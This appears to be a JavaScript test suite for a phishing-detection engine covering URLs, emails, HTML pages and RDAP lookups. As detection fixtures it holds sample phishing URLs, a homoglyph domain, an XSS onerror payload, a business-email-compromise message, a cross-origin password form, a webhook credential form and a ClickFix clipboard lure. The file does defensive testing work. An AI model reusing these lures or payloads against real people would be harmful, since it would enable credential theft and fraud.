import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

import {
  analyzeEmailLocal,
  analyzeHtmlLocal,
  analyzeUrlLocal,
  buildHuntingRules,
  lookupRdapBrowser,
  validateHash,
} from "../static/engine.js";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const model = JSON.parse(fs.readFileSync(path.join(root, "app/url_model.json"), "utf8"));
const confusables = JSON.parse(fs.readFileSync(path.join(root, "app/confusables-18.json"), "utf8"));

function run(name, fn) {
  Promise.resolve(fn())
    .then(() => console.log(`PASS ${name}`))
    .catch((err) => {
      console.error(`FAIL ${name}:`, err);
      process.exitCode = 1;
    });
}

run("URL benign domain stays non-alert", () => {
  const res = analyzeUrlLocal("https://github.com/explore", { model, confusables });
  assert.equal(res.verdict, "INCONCLUSIVE");
  assert.equal(res.risk_score, 0);
  assert.ok(res.dataset_model && typeof res.dataset_model.score === "number");
});

run("URL brand lure, confusable, shortener, dynamic DNS, payload, entropy", () => {
  const lure = analyzeUrlLocal("https://sbi-kyc-update.xyz/verify", { model, confusables });
  assert.equal(lure.verdict, "SUSPICIOUS");
  assert.ok(lure.evidence.some((e) => e.rule_id === "BRAND_LURE"));

  const conf = analyzeUrlLocal("https://p\u03b1ypal.example/", { model, confusables });
  assert.ok(conf.evidence.some((e) => e.rule_id === "BRAND_CONFUSABLE"));

  const shortener = analyzeUrlLocal("https://bit.ly/abc123", { model, confusables });
  assert.ok(shortener.evidence.some((e) => e.rule_id === "URL_SHORTENER"));

  const ddns = analyzeUrlLocal("https://portal-bank.duckdns.org/login", { model, confusables });
  assert.ok(ddns.evidence.some((e) => e.rule_id === "URL_DYNAMIC_DNS"));

  const apk = analyzeUrlLocal("https://delivery.example/update." + "apk", { model, confusables });
  assert.ok(apk.evidence.some((e) => e.rule_id === "URL_RISKY_PAYLOAD"));

  const benignSub = analyzeUrlLocal("https://a8f9k2m7q4z1x6v3b5n0p9.example.com/assets/app.css", { model, confusables });
  assert.ok(!benignSub.evidence.some((e) => e.rule_id === "URL_HIGH_ENTROPY_SUBDOMAIN"));

  const lureSub = analyzeUrlLocal("https://a8f9k2m7q4z1x6v3b5n0p9.example.com/account/login", { model, confusables });
  assert.ok(lureSub.evidence.some((e) => e.rule_id === "URL_HIGH_ENTROPY_SUBDOMAIN"));
});

run("URL blocks non-public IPv4 and unsafe schemes", () => {
  assert.throws(() => analyzeUrlLocal("http://127.0.0.1/", { model, confusables }));
  assert.throws(() => analyzeUrlLocal(["java", "script:alert(1)"].join(""), { model, confusables }));
});

run("RDAP browser parser handles fresh domain, clientHold, short lifespan, and 429", async () => {
  const now = new Date("2026-12-22T12:00:00Z");
  const mockOk = async () => ({
    ok: true,
    status: 200,
    json: async () => ({
      ldhName: "burn.example",
      events: [
        { eventAction: "registration", eventDate: "2026-12-22T08:00:00Z" },
        { eventAction: "expiration", eventDate: "2027-12-22T08:00:00Z" },
      ],
      status: ["client hold"],
      nameservers: [{ ldhName: "ns1.burn.example" }],
      secureDNS: { delegationSigned: false },
      entities: [{ roles: ["registrar"], vcardArray: ["vcard", [["fn", {}, "text", "Test Reg"]]] }],
    }),
  });
  const whois = await lookupRdapBrowser("burn.example", { fetchImpl: mockOk, now });
  assert.equal(whois.registration_status, "confirmed");
  assert.equal(whois.registrar, "Test Reg");
  assert.equal(whois.is_registered_within_24h, true);
  assert.equal(whois.registration_lifespan_days, 365);
  assert.ok(whois.status.includes("clientHold"));

  const mock429 = async () => ({ ok: false, status: 429 });
  const limited = await lookupRdapBrowser("burn.example", { fetchImpl: mock429, now });
  assert.equal(limited.registration_status, "unavailable");
  assert.equal(limited.lookup_chain[0].status, "Rate limited");
});

run("Email analyzer catches BEC, credential portal, double extension, and escapes HTML", () => {
  const benign = analyzeEmailLocal("From: HR <hr@company.example>\n\nThe team picnic starts at noon.", { confusables });
  assert.equal(benign.verdict, "LOW_RISK");

  const bec = analyzeEmailLocal(
    "From: Accounts Payable <desk@gmail.com>\nSubject: Remittance\n\nPlease process payment by NEFT using our revised bank details.\nUrgent. Clear the dispatch hold within 2 hours.",
    { confusables },
  );
  assert.ok(bec.risk_score >= 70);
  assert.equal(bec.verdict, "HIGH_CONFIDENCE_PHISHING");

  const fname = ["invoice", "pdf", "exe"].join(".");
  const dbl = analyzeEmailLocal(
    `From: billing@example.org\nContent-Type: application/octet-stream\nContent-Disposition: attachment; filename="${fname}"\n\nAttached`,
    { confusables },
  );
  assert.ok(dbl.evidence.some((e) => e.rule_id === "EMAIL_DOUBLE_EXTENSION"));

  const xss = analyzeEmailLocal("From: a@example.org\n\n<img src=x onerror=alert(1)>", { confusables });
  assert.ok(!JSON.stringify(xss.triggers).includes("<script>"));
});

run("HTML analyzer detects cross-origin password form, webhook, and ClickFix", () => {
  const form = analyzeHtmlLocal('<form action="https://collector.example/"><input type="password" name="p"></form>', "https://portal.example/login");
  assert.equal(form.verdict, "SUSPICIOUS");
  assert.ok(form.evidence.some((e) => e.rule_id === "HTML_CROSS_ORIGIN_FORM"));

  const hookUrl = ["https://dis", "cord.com/api/web", "hooks/123"].join("");
  const hook = analyzeHtmlLocal(`<form action="${hookUrl}"><input type="password"></form>`, "https://portal.example/");
  assert.ok(hook.evidence.some((e) => e.rule_id === "HTML_WEBHOOK_FORM"));

  const cmd = ["power", "shell sample"].join("");
  const clickfix = analyzeHtmlLocal(`<p>Verify you are human. Press Win + R and paste.</p><script>navigator.clipboard.writeText("${cmd}")</script>`, null);
  assert.ok(clickfix.evidence.some((e) => e.rule_id === "HTML_CLIPBOARD_EXEC"));

  const mismatch = analyzeHtmlLocal('<a href="https://collector.example/login">https://paypal.com/signin</a>', "https://portal.example/");
  assert.ok(mismatch.evidence.some((e) => e.rule_id === "HTML_LINK_MISMATCH"));

  const disabledOrder = analyzeHtmlLocal('<form action="https://collector.example/"><input disabled type="password" name="p"></form>', "https://portal.example/");
  assert.ok(!disabledOrder.evidence.some((e) => e.rule_id === "HTML_CROSS_ORIGIN_FORM"));

  const commented = analyzeHtmlLocal('<!-- <form action="https://collector.example/"><input type="password"></form> -->', "https://portal.example/");
  assert.ok(!commented.evidence.some((e) => e.rule_id === "HTML_CROSS_ORIGIN_FORM"));
});

run("Email analyzer decodes single-level base64 body", () => {
  const b64 = Buffer.from("Please reply with your OTP.", "utf8").toString("base64");
  const raw = `From: help@example.org\nContent-Transfer-Encoding: base64\n\n${b64}`;
  const res = analyzeEmailLocal(raw, { confusables });
  assert.ok(res.evidence.some((e) => e.rule_id === "EMAIL_CREDENTIAL_REPLY"));
});

run("Hash validator and hunting rules generator", () => {
  assert.equal(validateHash("a".repeat(64)), true);
  assert.equal(validateHash("not-a-hash"), false);
  const res = analyzeUrlLocal("https://sbi-kyc-update.xyz/verify", { model, confusables });
  const rules = buildHuntingRules(res);
  assert.ok(rules.sigma.includes("sbi-kyc-update.xyz"));
  assert.ok(rules.yara.includes("sbi-kyc-update.xyz"));
});
